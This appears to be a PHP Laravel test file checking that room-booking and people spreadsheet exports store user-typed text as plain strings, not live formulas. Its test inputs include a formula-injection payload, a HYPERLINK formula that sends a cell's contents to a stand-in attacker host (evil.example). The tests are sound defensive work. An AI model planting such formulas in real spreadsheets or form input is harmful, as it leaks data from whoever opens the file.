<?php

namespace Tests\Feature;

use App\Exports\RoomsBookingsExport;
use App\Exports\Table;
use App\Services\Rooms\Bookings;
use Illuminate\Foundation\Testing\RefreshDatabase;
use PhpOffice\PhpSpreadsheet\Cell\DataType;
use PhpOffice\PhpSpreadsheet\IOFactory;
use Symfony\Component\HttpFoundation\StreamedResponse;
use Tests\TestCase;

/** Text a person typed must never become a spreadsheet formula (e.g. =HYPERLINK(...)) for whoever opens an export. */
class ExportSafetyTest extends TestCase
{
    use RefreshDatabase;
    use RoomsFixtures;

    private const FORMULAS = ['=HYPERLINK("http://evil.example/?"&A2,"click")', '=1+1', '+SUM(A1:A2)', '-2+3', '@SUM(1)'];

    private function cellsOf(StreamedResponse $response): array
    {
        ob_start();
        $response->sendContent();
        $path = sys_get_temp_dir().'/export-'.bin2hex(random_bytes(3)).'.xlsx';
        file_put_contents($path, ob_get_clean());
        $sheet = IOFactory::load($path)->getActiveSheet();
        @unlink($path);

        return $this->flatten($sheet);
    }

    /** @return array<string, array{value: mixed, formula: bool, type: string}> plain data (cells die with their workbook) */
    private function flatten($sheet): array
    {
        $cells = [];
        foreach ($sheet->getRowIterator() as $row) {
            foreach ($row->getCellIterator() as $cell) {
                $cells[$cell->getCoordinate()] = ['value' => $cell->getValue(), 'formula' => $cell->isFormula(), 'type' => $cell->getDataType()];
            }
        }

        return $cells;
    }

    public function test_the_people_and_table_exports_write_formulas_as_plain_text(): void
    {
        $table = (new Table('People'))->sheet('People', ['Name', 'Job'], array_map(fn ($f) => [$f, $f], self::FORMULAS));
        $cells = $this->cellsOf($table->download('people.xlsx'));

        $found = 0;
        foreach ($cells as $coordinate => $cell) {
            $this->assertFalse($cell['formula'], "$coordinate became a formula");
            if (in_array($cell['value'], self::FORMULAS, true)) {
                $found++;
                $this->assertSame(DataType::TYPE_STRING, $cell['type']);
            }
        }
        $this->assertSame(count(self::FORMULAS) * 2, $found, 'the text itself is kept intact');
    }

    public function test_the_rooms_export_writes_titles_and_descriptions_as_plain_text(): void
    {
        $this->setUpRooms();
        $employee = $this->makeUser(['employee']);
        foreach (self::FORMULAS as $i => $formula) {
            app(Bookings::class)->create($employee, $this->input(null, ['title' => $formula, 'description' => $formula, 'start' => sprintf('%02d:00', 8 + $i), 'end' => sprintf('%02d:30', 8 + $i)]));
        }

        $cells = $this->cellsOf(app(RoomsBookingsExport::class)->download('2026-12-01', '2026-12-31'));

        $found = 0;
        foreach ($cells as $coordinate => $cell) {
            $this->assertFalse($cell['formula'], "$coordinate became a formula");
            $found += in_array($cell['value'], self::FORMULAS, true) ? 1 : 0;
        }
        $this->assertSame(count(self::FORMULAS) * 2, $found);
    }
}
